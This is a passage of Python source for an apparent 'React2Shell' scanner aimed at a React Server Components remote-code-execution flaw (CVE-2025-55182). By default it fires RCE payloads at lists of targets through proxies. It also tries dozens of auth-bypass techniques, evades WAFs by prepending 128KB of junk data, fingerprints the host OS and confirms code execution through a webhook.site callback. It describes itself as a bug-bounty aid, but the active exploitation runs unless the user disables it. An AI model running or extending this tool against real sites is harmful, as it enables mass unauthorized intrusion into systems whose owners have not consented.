        if js_findings.get('rsc_enabled') or js_findings.get('server_components'):
            score += 15
            factors.append("+15: React Server Components enabled")

        # Server Actions detected (+10)
        if server_actions.get('detected'):
            score += 10
            factors.append(f"+10: Server Actions detected ({len(server_actions.get('indicators', []))} indicators)")

        # RSC frameworks detected (+10)
        if js_findings.get('rsc_frameworks'):
            score += 10
            factors.append(f"+10: RSC framework ({', '.join(js_findings['rsc_frameworks'])})")

        # Active probe confirmation (+15)
        if probe_result.get('rsc_response') or probe_result.get('flight_format'):
            score += 15
            factors.append("+15: Active probe confirmed RSC")

        # Streaming detected (+5)
        streaming_endpoints = [e for e in endpoints if e.get('streaming')]
        if streaming_endpoints:
            score += 5
            factors.append("+5: Streaming responses detected")

        # WAF protection (-10 if protected)
        if waf_info.get('protected'):
            score -= 10
            factors.append(f"-10: WAF protection ({waf_info.get('waf_type')})")

        # ============================================================
        # v2.15 NEW SCORING FACTORS (11 additional detection techniques)
        # ============================================================

        # #1: Server reference manifest exposed (+20) - HIGH VALUE
        if manifest_info and manifest_info.get('found'):
            score += 20
            func_count = manifest_info.get('function_count', 0)
            factors.append(f"+20: Server reference manifest exposed ({func_count} functions)")
            if manifest_info.get('dangerous_patterns'):
                score += 5
                factors.append(f"+5: Dangerous patterns in manifest ({', '.join(manifest_info['dangerous_patterns'][:2])})")

        # #2: Client/server boundary violations (+10)
        if boundary_violations and boundary_violations.get('detected'):
            score += 10
            violation_count = len(boundary_violations.get('missing_use_client', []))
            factors.append(f"+10: Boundary violations ({violation_count} files)")

        # #3: Dynamic server functions (+15) - HIGH RISK
        if dynamic_functions and dynamic_functions.get('detected'):
            if dynamic_functions.get('risk_level') == 'high':
                score += 15
                factors.append("+15: Dynamic server functions (HIGH RISK)")
            else:
                score += 10
                factors.append("+10: Dynamic server functions detected")

        # #4: Error disclosure (+8)
        if error_disclosure and error_disclosure.get('tested'):
            if error_disclosure.get('version_leaked'):
                score += 8
                factors.append("+8: Version info leaked via errors")
            elif error_disclosure.get('config_leaked'):
                score += 5
                factors.append("+5: Config info leaked via errors")

        # #5: Webpack module boundaries (+10)
        if webpack_analysis and webpack_analysis.get('analyzed'):
            if webpack_analysis.get('server_function_refs'):
                score += 10
                ref_count = len(webpack_analysis['server_function_refs'])
                factors.append(f"+10: Server function refs in webpack ({ref_count})")
            if webpack_analysis.get('suspicious_patterns'):
                score += 5
                factors.append("+5: Suspicious patterns in webpack")

        # #6: Route handlers wrapping RSC (+8)
        if route_handlers and route_handlers.get('rsc_wrappers'):
            score += 8
            wrapper_count = len(route_handlers['rsc_wrappers'])
            factors.append(f"+8: Route handlers wrapping RSC ({wrapper_count})")

        # #7: Client-side RSC calls (+5) - Lower priority
        if client_rsc_calls and client_rsc_calls.get('detected'):
            score += 5
            factors.append("+5: Client-side RSC calls detected")

        # #8: Source maps exposed (+8)
        if sourcemaps and sourcemaps.get('exposed'):
            score += 8
            file_count = len(sourcemaps.get('files_found', []))
            factors.append(f"+8: Source maps exposed ({file_count} files)")
            if sourcemaps.get('server_directives_exposed'):
                score += 5
                factors.append("+5: Server directives in source maps")

        # #10: Experimental features (+10) - Higher risk
        if experimental and experimental.get('detected'):
            score += 10
            features = ', '.join(experimental.get('features', [])[:2])
            factors.append(f"+10: Experimental features ({features})")

        # #11: Indirect RSC invocation (+8)
        if indirect and indirect.get('detected'):
            score += 8
            sources = []
            if indirect.get('trpc'): sources.append('tRPC')
            if indirect.get('graphql'): sources.append('GraphQL')
            if indirect.get('webhooks'): sources.append('Webhooks')
            factors.append(f"+8: Indirect RSC invocation ({', '.join(sources)})")

        # ============================================================
        # End of v2.15 scoring factors
        # ============================================================

        # ============================================================
        # v2.18 AUTH BYPASS SCORING FACTORS
        # ============================================================

        # Auth bypass with Flight protocol confirmed (+30) - CRITICAL
        if auth_bypass_results and auth_bypass_results.get('flight_protocol_on_bypass'):
            score += 30
            bypass_count = auth_bypass_results.get('successful_bypass_count', 0)
            factors.append(f"+30: AUTH BYPASS + Flight protocol ({bypass_count} bypasses)")

        # Auth bypass found without Flight protocol (+15) - Still significant
        elif auth_bypass_results and auth_bypass_results.get('successful_bypass_count', 0) > 0:
            bypass_count = auth_bypass_results.get('successful_bypass_count', 0)
            score += 15
            factors.append(f"+15: Auth bypass found ({bypass_count} bypasses, no RSC)")

        # Endpoints requiring auth but no bypass (+5) - Indicates protected RSC
        elif auth_bypass_results and auth_bypass_results.get('tested') and auth_bypass_results.get('endpoints_requiring_auth'):
            auth_count = len(auth_bypass_results['endpoints_requiring_auth'])
            score += 5
            factors.append(f"+5: RSC endpoints require auth ({auth_count} protected)")

        # ============================================================
        # End of v2.18 scoring factors
        # ============================================================

        # Cap score at 100
        score = min(score, 100)
        score = max(score, 0)

        # Determine confidence level
        if score >= 65:
            confidence = 'high'
        elif score >= 35:
            confidence = 'medium'
        elif score >= 15:
            confidence = 'low'
        else:
            confidence = 'none'

        return {
            'score': score,
            'confidence': confidence,
            'factors': factors,
        }

    def scan_target(self, url):
        """Perform complete scan on a single target - v2.19 with RCE payload testing"""
        url = self.normalize_url(url)
        
        # Determine scan mode for logging
        if self.enable_payload_test and self.payload_tester:
            callback_info = ""
            if self.callback_url:
                callback_info = f" (with callback: {self.callback_url})"
            self.log(f"Testing RCE payloads: {url}{callback_info}", "INFO")
        elif self.enable_auth_bypass:
            self.log(f"Scanning with auth-bypass: {url}", "INFO")
        else:
            self.log(f"Scanning (indicator-only): {url}", "INFO")

        result = {
            'url': url,
            'timestamp': datetime.now().isoformat(),
            'vulnerable': False,
            'confidence': 'none',
            'confidence_score': 0,
            'indicators': {},
            'endpoints': [],
            'findings': {},
            'waf_protection': {},
            'server_actions': {},
            'package_info': {},
            'probe_result': {},
            'waf_bypass': {},
            'scan_analysis': {},
            'assessment_reason': '',
            'score_factors': [],
            'threat_context': 'Active exploitation by Chinese APT groups (Dec 2025)',
            # v2.15 new fields
            'server_manifest': {},
            'boundary_violations': {},
            'dynamic_functions': {},
            'error_disclosure': {},
            'webpack_analysis': {},
            'route_handlers': {},
            'client_rsc_calls': {},
            'sourcemaps': {},
            'build_forensics': {},
            'experimental_features': {},
            'indirect_invocation': {},
            # v2.18 new field
            'auth_bypass': {},
            # v2.19 new fields
            'rce_test': {},
            'rce_confirmed': False,
        }

        # ============================================================
        # v2.19 - STEP 0: ACTIVE RCE PAYLOAD TESTING (runs FIRST)
        # If RCE is confirmed, stop scanning and report immediately
        # ============================================================
        if self.enable_payload_test and self.payload_tester:
            # Log message already shown above, but add callback info if executing
            if self.callback_url:
                self.log(f"Executing payloads with callback verification: {url}", "INFO")

            # Get proxy if available
            proxies = None
            if self.proxy_manager:
                proxies = self.proxy_manager.get_proxy()

            # Determine SSL verification
            verify_ssl = self.ca_cert if self.ca_cert else self.verify_ssl

            # Run RCE payload test
            rce_result = self.payload_tester.test_rce(
                url,
                proxies=proxies,
                verify_ssl=verify_ssl
            )

            result['rce_test'] = rce_result

            # Track WAF bypass blocks (WAF bypass attempted but still blocked)
            if rce_result.get('all_attempts'):
                for attempt in rce_result.get('all_attempts', []):
                    if attempt.get('waf_bypass') and attempt.get('bypass_status') == 403:
                        # WAF bypass was attempted but still returned 403
                        bypass_check = attempt.get('bypass_rce_check', {})
                        if not bypass_check.get('confirmed', False):
                            # Bypass failed - still blocked
                            self._waf_bypass_blocks += 1
                            break  # Count once per target

            # If RCE CONFIRMED, stop scanning and report immediately
            if rce_result.get('rce_confirmed'):
                result['rce_confirmed'] = True
                result['vulnerable'] = True
                result['confidence'] = 'critical'
                result['confidence_score'] = 100

                # Track confirmed target
                self._rce_confirmed_targets.append({
                    'url': url,
                    'payload': rce_result.get('payload_used'),
                    'endpoint': rce_result.get('successful_endpoint'),
                    'os': rce_result.get('os_detected', {}).get('os', 'unknown'),
                    'evidence': rce_result.get('response_evidence'),
                    'callback_url': rce_result.get('callback_url'),
                    'waf_bypass_used': rce_result.get('waf_bypass_used', False)
                })

                # Build assessment reason
                os_info = rce_result.get('os_detected', {}).get('os', 'unknown')
                payload = rce_result.get('payload_used', 'unknown')
                endpoint = rce_result.get('successful_endpoint', '/')
                evidence = rce_result.get('response_evidence', {}).get('method', 'unknown')

                result['assessment_reason'] = (
                    f"RCE CONFIRMED (Score: 100/100): "
                    f"Payload '{payload}' successful on {endpoint}; "
                    f"OS: {os_info}; Verification: {evidence}"
                )

                result['score_factors'] = [
                    'RCE payload executed successfully',
                    f'Payload: {payload}',
                    f'Endpoint: {endpoint}',
                    f'OS detected: {os_info}',
                    f'Verification method: {evidence}',
                ]

                if rce_result.get('waf_bypass_used'):
                    result['score_factors'].append('WAF bypass was required')

                if rce_result.get('callback_url'):
                    result['score_factors'].append(f'Callback URL: {rce_result["callback_url"]}')

                # Print RCE confirmation banner with full details
                print(f"\n{'='*80}")
                print(f"[\033[91m!!! RCE CONFIRMED !!!\033[0m] {url}")
                print(f"{'='*80}")
                print(f"\n  TARGET DETAILS:")
                print(f"  ---------------")
                print(f"  URL: {url}")
                print(f"  Payload: {payload}")
                print(f"  Endpoint: {endpoint}")
                print(f"  OS Detected: {os_info}")
                print(f"  Verification Method: {evidence}")
                if rce_result.get('waf_bypass_used'):
                    print(f"  WAF Bypass: \033[93mUsed (128KB junk data prepend)\033[0m")

                # Print request details
                req_details = rce_result.get('request_details', {})
                if req_details:
                    print(f"\n  REQUEST DETAILS:")
                    print(f"  ----------------")
                    print(f"  Method: {req_details.get('method', 'POST')}")
                    print(f"  Full URL: {req_details.get('url', url + endpoint)}")
                    print(f"  Content-Type: {req_details.get('content_type', 'multipart/form-data')}")
                    proxy_ip = req_details.get('proxy_ip')
                    if proxy_ip:
                        print(f"  Proxy IP (Exit Node): {proxy_ip}")
                    print(f"\n  Headers Sent:")
                    for hdr, val in req_details.get('headers', {}).items():
                        print(f"    {hdr}: {val}")
                    print(f"\n  Response Status: {req_details.get('response_status', 'N/A')}")

                # Print callback info
                if rce_result.get('callback_url'):
                    print(f"\n  CALLBACK VERIFICATION:")
                    print(f"  ----------------------")
                    print(f"  Callback URL: {rce_result['callback_url']}")
                    print(f"  \033[93m[!] CHECK YOUR WEBHOOK FOR REQUEST WITH ?r=11111\033[0m")

                # Print curl command
                curl_cmd = rce_result.get('curl_command')
                if curl_cmd:
                    print(f"\n  CURL COMMAND (for reproduction):")
                    print(f"  ---------------------------------")
                    # Truncate if too long (WAF bypass payloads are huge)
                    if len(curl_cmd) > 500:
                        print(f"  [Payload truncated - full command in results JSON]")
                        print(f"  curl -X POST '{req_details.get('url', url)}' \\")
                        print(f"    -H 'Content-Type: {req_details.get('content_type', 'multipart/form-data')}' \\")
                        print(f"    -H 'Next-Action: x' \\")
                        print(f"    --data-raw '<PAYLOAD_BODY>'")
                    else:
                        for line in curl_cmd.split('\n'):
                            print(f"  {line}")

                print(f"\n{'='*80}")
                print(f"[\033[92mSCANNING STOPPED\033[0m] - Target confirmed vulnerable")
                print(f"{'='*80}")
                print(f"\n\033[93m[!] Full reproduction steps saved to results JSON\033[0m")
                print(f"\033[93m[!] See 'reproduction_steps' field for bug bounty report\033[0m\n")

                # Store reproduction steps in result
                result['reproduction_steps'] = rce_result.get('reproduction_steps')
                result['curl_command'] = rce_result.get('curl_command')
                result['request_details'] = rce_result.get('request_details')

                # STOP SCANNING - return immediately
                return result

            else:
                self.log(f"RCE not confirmed via payload testing, continuing with indicator scan", "INFO")

        # ============================================================
        # Continue with indicator-based detection if RCE not confirmed
        # ============================================================

        # Step 1: Check for WAF protection
        waf_info = self.detect_waf_protection(url)
        result['waf_protection'] = waf_info
        
        # Track all detected WAFs
        if waf_info.get('waf_types_detected'):
            for waf_type in waf_info['waf_types_detected']:
                self._detected_wafs.add(waf_type)
        
        # Step 1.5: Detect cloud provider
        cloud_info = self.detect_cloud_provider(url, response)
        result['cloud_provider'] = cloud_info
        
        # Track all detected cloud providers
        if cloud_info.get('providers_detected'):
            for provider in cloud_info['providers_detected']:
                self._detected_cloud_providers.add(provider)

        if waf_info['protected']:
            self.log(f"WAF detected: {waf_info['waf_type']}", "WARN")
            if waf_info['note']:
                self.log(waf_info['note'], "INFO")

        # Step 2: Check headers
        response, header_indicators = self.check_headers(url)
        if not response:
            result['error'] = 'Failed to connect'
            return result

        result['indicators'] = header_indicators

        # Step 3: Check JavaScript bundles
        js_findings = self.check_javascript_bundles(url, response)
        result['findings'] = js_findings

        # Step 4: Check for RSC endpoints with auth bypass (v2.18)
        if self.enable_auth_bypass:
            endpoints, auth_bypass_results = self.check_rsc_endpoints_with_auth_bypass(url)
            result['auth_bypass'] = auth_bypass_results
            
            # Track auth bypass blocks (all attempts failed)
            if (auth_bypass_results.get('tested') and 
                auth_bypass_results.get('total_bypasses_attempted', 0) > 0 and
                auth_bypass_results.get('successful_bypass_count', 0) == 0):
                # All auth bypass attempts were blocked
                self._auth_bypass_blocks += 1
        else:
            endpoints = self.check_rsc_endpoints(url)
            result['auth_bypass'] = {'tested': False}
        result['endpoints'] = endpoints

        # Step 5: Detect Server Actions (Suggestion 2)
        server_actions = self.detect_server_actions(url, response)
        result['server_actions'] = server_actions

        # Step 6: Check for exposed package.json (Suggestion 3)
        package_info = self.check_package_json(url)
        result['package_info'] = package_info

        # Step 7: Active vulnerability probe (Suggestion 8)
        probe_result = self.active_vulnerability_probe(url, endpoints)
        result['probe_result'] = probe_result

        # Step 8: Test WAF bypass opportunities (Suggestion 9) - only if WAF detected
        if waf_info['protected']:
            waf_bypass = self.test_waf_bypass(url)
            result['waf_bypass'] = waf_bypass

        # ============================================================
        # v2.15 NEW DETECTION METHODS (Steps 9-19)
        # ============================================================

        # Step 9: Analyze server reference manifest
        manifest_info = self.analyze_server_reference_manifest(url)
        result['server_manifest'] = manifest_info

        # Step 10: Detect client/server boundary violations
        boundary_violations = self.detect_client_server_boundary_violations(url, response)
        result['boundary_violations'] = boundary_violations

        # Step 11: Detect dynamic server functions
        dynamic_functions = self.detect_dynamic_server_functions(url, response)
        result['dynamic_functions'] = dynamic_functions

        # Step 12: Test error disclosure
        error_disclosure = self.test_error_disclosure(url, endpoints)
        result['error_disclosure'] = error_disclosure

        # Step 13: Analyze webpack module boundaries
        webpack_analysis = self.analyze_webpack_module_boundaries(url)
        result['webpack_analysis'] = webpack_analysis

        # Step 14: Detect route handlers
        route_handlers = self.detect_route_handlers(url)
        result['route_handlers'] = route_handlers

        # Step 15: Detect client-side RSC calls
        client_rsc_calls = self.detect_client_rsc_calls(url, response)
        result['client_rsc_calls'] = client_rsc_calls

        # Step 16: Analyze source maps
        sourcemaps = self.analyze_source_maps(url, response)
        result['sourcemaps'] = sourcemaps

        # Step 17: Extract build forensics
        build_forensics = self.extract_build_forensics(url, response)
        result['build_forensics'] = build_forensics

        # Step 18: Detect experimental features
        experimental = self.detect_experimental_features(url)
        result['experimental_features'] = experimental

        # Step 19: Detect indirect RSC invocation
        indirect = self.detect_indirect_rsc_invocation(url, response)
        result['indirect_invocation'] = indirect

        # ============================================================
        # End of v2.15 new detection methods
        # ============================================================

        # Build scan analysis summary
        flight_endpoints = [e for e in endpoints if e.get('flight_protocol')]
        streaming_endpoints = [e for e in endpoints if e.get('streaming')]

        # Get auth bypass summary for scan analysis
        auth_bypass_info = result.get('auth_bypass', {})
        auth_bypassed_endpoints = [e for e in endpoints if e.get('auth_bypass')]

        result['scan_analysis'] = {
            'js_bundles_found': js_findings.get('js_bundles_found', 0),
            'js_bundles_analyzed': js_findings.get('js_bundles_analyzed', 0),
            'endpoints_checked': 15,  # Updated count for expanded endpoints
            'endpoints_responding': len(endpoints),
            'flight_protocol_endpoints': len(flight_endpoints),
            'streaming_endpoints': len(streaming_endpoints),
            'nextjs_header_present': header_indicators.get('nextjs', False),
            'rsc_content_type': header_indicators.get('react_server', False),
            'server_actions_detected': server_actions.get('detected', False),
            'package_info_found': package_info.get('found', False),
            'active_probe_confirmed': probe_result.get('rsc_response', False) or probe_result.get('flight_format', False),
            # v2.15 new analysis fields
            'server_manifest_found': manifest_info.get('found', False),
            'boundary_violations_detected': boundary_violations.get('detected', False),
            'dynamic_functions_detected': dynamic_functions.get('detected', False),
            'error_disclosure_found': error_disclosure.get('version_leaked', False) or error_disclosure.get('config_leaked', False),
            'webpack_server_refs_found': len(webpack_analysis.get('server_function_refs', [])) > 0,
            'route_handlers_found': route_handlers.get('found', False),
            'client_rsc_calls_detected': client_rsc_calls.get('detected', False),
            'sourcemaps_exposed': sourcemaps.get('exposed', False),
            'experimental_features_detected': experimental.get('detected', False),
            'indirect_invocation_detected': indirect.get('detected', False),
            # v2.18 auth bypass analysis fields
            'auth_bypass_tested': auth_bypass_info.get('tested', False),
            'auth_bypass_found': auth_bypass_info.get('successful_bypass_count', 0) > 0,
            'auth_bypass_count': auth_bypass_info.get('successful_bypass_count', 0),
            'auth_bypass_with_rsc': auth_bypass_info.get('flight_protocol_on_bypass', False),
            'auth_protected_endpoints': len(auth_bypass_info.get('endpoints_requiring_auth', [])),
            'endpoints_via_bypass': len(auth_bypassed_endpoints),
        }

        # Step 20: Calculate confidence score (with v2.15 factors)
        # Get auth bypass results for scoring
        auth_bypass = result.get('auth_bypass', {})

        score_result = self.calculate_confidence_score(
            js_findings, endpoints, header_indicators,
            server_actions, package_info, probe_result, waf_info,
            # v2.15 new parameters
            manifest_info=manifest_info,
            boundary_violations=boundary_violations,
            dynamic_functions=dynamic_functions,
            error_disclosure=error_disclosure,
            webpack_analysis=webpack_analysis,
            route_handlers=route_handlers,
            client_rsc_calls=client_rsc_calls,
            sourcemaps=sourcemaps,
            experimental=experimental,
            indirect=indirect,
            # v2.18 new parameter
            auth_bypass_results=auth_bypass
        )

        result['confidence_score'] = score_result['score']
        result['score_factors'] = score_result['factors']
        
        # Add fingerprinting summary for easy querying per URL
        # This consolidates all key information: WAF, cloud provider, OS, blocked status
        fingerprinting_summary = {
            'waf': {
                'protected': waf_info.get('protected', False),
                'waf_type': waf_info.get('waf_type'),
                'waf_types_detected': waf_info.get('waf_types_detected', [])
            },
            'cloud_provider': {
                'provider': cloud_info.get('provider'),
                'providers_detected': cloud_info.get('providers_detected', []),
                'version': cloud_info.get('version'),
                'service': cloud_info.get('version_info', {}).get('service'),
                'region': cloud_info.get('version_info', {}).get('region')
            },
            'os': result.get('os_detected') or result.get('rce_test', {}).get('os_detected', {}),
            'blocked_status': {
                'waf_bypass_blocked': False,
                'auth_bypass_blocked': False
            }
        }
        
        # Check if WAF bypass was blocked
        rce_test = result.get('rce_test', {})
        if rce_test.get('all_attempts'):
            for attempt in rce_test['all_attempts']:
                if (attempt.get('waf_bypass') and 
                    attempt.get('bypass_status') == 403 and
                    not attempt.get('bypass_rce_check', {}).get('confirmed', False)):
                    fingerprinting_summary['blocked_status']['waf_bypass_blocked'] = True
                    break
        
        # Check if auth bypass was blocked
        auth_bypass_info = result.get('auth_bypass', {})
        if (auth_bypass_info.get('tested') and 
            auth_bypass_info.get('total_bypasses_attempted', 0) > 0 and
            auth_bypass_info.get('successful_bypass_count', 0) == 0):
            fingerprinting_summary['blocked_status']['auth_bypass_blocked'] = True
        
        result['fingerprinting_summary'] = fingerprinting_summary

        # Determine vulnerability status based on score (Fix #4: Improved false positive filtering)
        # Requires minimum score of 35 for VULNERABLE status (stronger evidence required)
        if score_result['score'] >= 65:
            result['vulnerable'] = True
            result['confidence'] = 'high'

            # Build detailed reason
            version_info = js_findings.get('react_version') or package_info.get('react_version', 'unknown')
            framework_info = ""
            if js_findings.get('rsc_frameworks'):
                framework_info = f" | Frameworks: {', '.join(js_findings['rsc_frameworks'])}"
            result['assessment_reason'] = f"VULNERABLE (Score: {score_result['score']}/100): {'; '.join(score_result['factors'][:3])}{framework_info}"
            self.log(f"[\033[91mCRITICAL\033[0m] VULNERABLE (HIGH - Score: {score_result['score']}): {url}", "FOUND")

        elif score_result['score'] >= 35:
            result['vulnerable'] = True
            result['confidence'] = 'medium'
            result['assessment_reason'] = f"LIKELY VULNERABLE (Score: {score_result['score']}/100): {'; '.join(score_result['factors'][:3])}"
            self.log(f"[\033[93mWARNING\033[0m] VULNERABLE (MEDIUM - Score: {score_result['score']}): {url}", "FOUND")

        elif score_result['score'] >= 15:
            result['vulnerable'] = True
            result['confidence'] = 'low'
            result['assessment_reason'] = f"POSSIBLY VULNERABLE (Score: {score_result['score']}/100): {'; '.join(score_result['factors'][:3])}"
            self.log(f"[\033[92mINFO\033[0m] POSSIBLE (LOW - Score: {score_result['score']}): {url}", "FOUND")

        else:
            # NOT VULNERABLE - build detailed explanation
            reasons = []
            if not header_indicators.get('nextjs'):
                reasons.append("No Next.js header")
            if not js_findings.get('react_19_detected'):
                reasons.append("No React 19.x detected")
            if not js_findings.get('server_components'):
                reasons.append("No RSC packages")
            if not flight_endpoints:
                reasons.append("No Flight protocol")
            if not server_actions.get('detected'):
                reasons.append("No Server Actions")

            result['assessment_reason'] = f"NOT VULNERABLE (Score: {score_result['score']}/100): {'; '.join(reasons[:4])}"

        return result
    
    def scan_from_file(self, filename):
        """Scan multiple targets from a file"""
        self.log(f"Loading targets from {filename}", "INFO")
        
        try:
            with open(filename, 'r') as f:
                targets = [line.strip() for line in f if line.strip() and not line.startswith('#')]
        except Exception as e:
            self.log(f"Error reading file: {str(e)}", "ERROR")
            return []
        
        self.log(f"Loaded {len(targets)} targets", "INFO")
        
        results = []
        
        # Use threading for parallel scanning
        with concurrent.futures.ThreadPoolExecutor(max_workers=self.threads) as executor:
            future_to_url = {executor.submit(self.scan_target, url): url for url in targets}
            
            for future in concurrent.futures.as_completed(future_to_url):
                url = future_to_url[future]
                try:
                    result = future.result()
                    results.append(result)
                except Exception as e:
                    self.log(f"Exception scanning {url}: {str(e)}", "ERROR")
                    results.append({
                        'url': url,
                        'error': str(e),
                        'vulnerable': False
                    })
        
        return results


def save_results(results, output_format='json', output_file=None):
    """Save scan results to file"""
    if output_format == 'json':
        output = json.dumps(results, indent=2)
        if output_file:
            with open(output_file, 'w') as f:
                f.write(output)
            print(f"\n[+] Results saved to {output_file}")
        else:
            print(output)
    
    elif output_format == 'csv':
        import csv
        if not output_file:
            output_file = f'scan_results_{datetime.now().strftime("%Y%m%d_%H%M%S")}.csv'
        
        with open(output_file, 'w', newline='') as f:
            writer = csv.writer(f)
            writer.writerow(['URL', 'Vulnerable', 'Confidence', 'React19', 'RSC', 'WAF', 'Endpoints'])
            
            for result in results:
                writer.writerow([
                    result['url'],
                    result.get('vulnerable', False),
                    result.get('confidence', 'none'),
                    result.get('findings', {}).get('react_19_detected', False),
                    result.get('findings', {}).get('rsc_enabled', False),
                    result.get('waf_protection', {}).get('waf_type', 'None'),
                    len(result.get('endpoints', []))
                ])
        
        print(f"\n[+] Results saved to {output_file}")
    
    elif output_format == 'txt':
        if not output_file:
            output_file = f'scan_results_{datetime.now().strftime("%Y%m%d_%H%M%S")}.txt'
        
        with open(output_file, 'w') as f:
            f.write("React2Shell (CVE-2025-55182) Scan Results\n")
            f.write("UPDATED: December 2025\n")
            f.write("=" * 60 + "\n\n")
            
            vulnerable_count = sum(1 for r in results if r.get('vulnerable'))
            f.write(f"Total Scanned: {len(results)}\n")
            f.write(f"Potentially Vulnerable: {vulnerable_count}\n")
            f.write(f"Scan Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n")
            
            f.write("THREAT CONTEXT:\n")
            f.write("- Active exploitation by Chinese APT groups (Dec 2025)\n")
            f.write("- 39% of cloud environments contain vulnerable instances\n")
            f.write("- 968,000+ servers potentially vulnerable\n\n")
            
            # Write vulnerable targets
            f.write("VULNERABLE TARGETS:\n")
            f.write("-" * 40 + "\n")
            vuln_results = [r for r in results if r.get('vulnerable')]
            if vuln_results:
                for result in vuln_results:
                    confidence = result.get('confidence', 'unknown').upper()
                    f.write(f"\n[{confidence}] {result['url']}\n")

                    if result.get('waf_protection', {}).get('protected'):
                        waf_type = result['waf_protection']['waf_type']
                        f.write(f"  WAF: {waf_type}\n")

                    if result.get('findings', {}).get('react_version'):
                        f.write(f"  Version: {result['findings']['react_version']}\n")

                    if result.get('findings', {}).get('react_19_detected'):
                        f.write(f"  React 19.x: YES\n")

                    if result.get('findings', {}).get('rsc_enabled'):
                        f.write(f"  RSC Enabled: YES\n")

                    if result.get('assessment_reason'):
                        f.write(f"  Assessment: {result['assessment_reason']}\n")

                    if result.get('endpoints'):
                        f.write(f"  RSC Endpoints: {len(result['endpoints'])}\n")
                        for endpoint in result['endpoints'][:3]:
                            flight = "[Flight]" if endpoint.get('flight_protocol') else ""
                            f.write(f"    - {endpoint['url']} {flight}\n")

                    f.write("\n")
            else:
                f.write("  None\n\n")

            # NOT VULNERABLE targets section removed - only show vulnerable targets in reports
        
        print(f"\n[+] Results saved to {output_file}")


def main():
    parser = argparse.ArgumentParser(
        description='React2Shell Scanner v2.25.0 - UPDATED December 2025',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
UPDATES in v2.25.0:
- OS fingerprinting with version detection (Windows Server, Ubuntu, Debian, CentOS)
- OS counting in scan summaries
- NVD OS vulnerability correlation

UPDATES in v2.24.0:
  - Proxy IP tracking: Captures exit node IP for each vulnerability detection
  - Enhanced reproduction steps with manual verification process

UPDATES in v2.23.0:
  - Enhanced logging: Shows NVD API key (masked) and Callback URL at scan start
  - Detailed scan activity logging: Displays when auth-bypass, payload execution, or callbacks are being used
  - Improved visibility: Scan messages now indicate specific actions (payload testing, auth-bypass, indicator-only)

UPDATES in v2.22:
  - Version bump to align with scanner suite

UPDATES in v2.19 (AGGRESSIVE MODE BY DEFAULT):
  - NEW: Active RCE payload testing with OS fingerprinting (enabled by default)
  - NEW: Multiple payload variants (Assetnote math, lachlan2k POCs, PowerShell)
  - NEW: Auto-detect Windows/Linux and use appropriate payloads
  - NEW: WAF bypass with junk data prepending (128KB default)
  - NEW: Stop-on-RCE - scanning stops immediately when RCE confirmed
  - NEW: Callback verification support (--callback or CALLBACK_URL env var)
  - NEW: CVE correlation now ON by default (use --no-cve-correlation to disable)
  - NEW: --safe-mode for indicator-only scanning (no active exploitation)
  - Use --no-payload-test to disable active RCE testing
  - Use --no-waf-bypass to disable WAF bypass attempts

UPDATES in v2.18:
  - Auth bypass scanning for RSC endpoints (enabled by default)
  - Auto-tries 50+ bypass techniques when encountering 400/401/403 on RSC endpoints
  - Use --no-auth-bypass to disable auth bypass scanning

UPDATES in v2.17:
  - Added internal domain pre-filtering (skips .test., .internal., .corp., .local.)
  - Added response caching to reduce bandwidth (package.json, manifests)
  - Smart retry logic: fast-fail on SSL errors for internal domains
  - CVE correlation integration (--correlate-cves flag)
  - Dead host detection: skip immediately on connection refused
  - Environment variable support for NVD_API_KEY
  - Bandwidth optimization: ~30% reduction on typical scans

UPDATES in v2.16:
  - Added --log-file option to capture all console output to file
  - Added --ca-cert option for custom CA certificates (corporate/internal domains)
  - Enhanced SSL error handling with specific diagnostic messages
  - Better guidance for WRONG_VERSION_NUMBER, CERTIFICATE_VERIFY_FAILED errors

UPDATES in v2.15:
  - Server Reference Manifest analysis (exposes callable server functions)
  - Client/Server boundary violation detection (missing "use client" directives)
  - Dynamic server function detection (dynamicFn, eval, Function patterns)
  - Error message disclosure testing (malformed payloads to leak version info)
  - Webpack module boundary analysis (module IDs, server:: function refs)
  - Next.js route handler detection (/api/rsc, /api/invoke, webhooks)
  - Client-side RSC call detection (unsafe fetch patterns)
  - Source map exposure analysis (.js.map files)
  - Build forensics extraction (timestamps, hashes)
  - Experimental features detection (experimental.serverActions)
  - Indirect RSC invocation detection (tRPC, GraphQL, webhooks)
  - Updated confidence scoring with 11 new factors

UPDATES in v2.13:
  - Added subdomain scanning depth control (-d/--depth 1-5)
  - Supports recursive subdomain enumeration with configurable depth
UPDATES in v2.12:
  - Increased default timeout to 15 seconds for better proxy compatibility
  - Enhanced troubleshooting documentation for timeouts and sudo/PROXY issues
UPDATES in v2.11:
  - Enhanced framework detection: React Router RSC, Vite RSC, Parcel RSC, RedwoodSDK, Waku
  - Added detection for react-server-dom-parcel and react-server-dom-turbopack
  - Framework-specific signatures in JS bundle analysis
UPDATES in v2.10:
  - Added scan_analysis field showing what was checked (JS bundles, endpoints)
  - Added assessment_reason explaining vulnerability determination
  - Enhanced summary output with detailed NOT VULNERABLE analysis
  - Tracks JS bundle analysis count for transparency
UPDATES in v2.9:
  - Replaced emojis with ANSI color-coded labels (bash-friendly)
  - Added version banners to all Python scripts
  - Streamlined PoC framework (math + callback only)
  - Updated playbooks with chmod reminders
UPDATES in v2.8:
  - ANSI color labels for terminal compatibility
  - Standardized version banners
UPDATES in v2.5:
  - Updated Playbook with latest Go 1.24.11 installation
  - Added comprehensive installation guide
  - Enhanced setup instructions
UPDATES in v2.2:
  - Added --proxy option for simpler proxy setup
  - Enhanced Playbook.md with tech-detect workflows
UPDATES in v2.1:
  - WAF detection (Cloudflare, AWS, Google Cloud)
  - Flight protocol verification
  - React 19.x specific detection

Examples:
  # Single target mode (like math_poc.py)
  python3 react_scanner_proxy.py -u https://target.com --callback "$CALLBACK_URL"

  # Full aggressive scan with callback (RECOMMENDED)
  export CALLBACK_URL="https://webhook.site/YOUR-ID"
  python3 react_scanner_proxy.py -f targets.txt --proxy "$PROXY"

  # Or specify callback directly
  python3 react_scanner_proxy.py -f targets.txt --proxy "$PROXY" --callback "https://webhook.site/YOUR-ID"

  # Safe mode (indicator-only, no RCE testing)
  python3 react_scanner_proxy.py -f targets.txt --proxy "$PROXY" --safe-mode

  # Disable specific features
  python3 react_scanner_proxy.py -f targets.txt --no-payload-test --no-waf-bypass

  # With researcher handle for bug bounty
  python3 react_scanner_proxy.py -u https://target.com --researcher yourhandle

  # Verbose scan with logging
  python3 react_scanner_proxy.py -f targets.txt --proxy "$PROXY" -v -o results.json --log-file scan.log

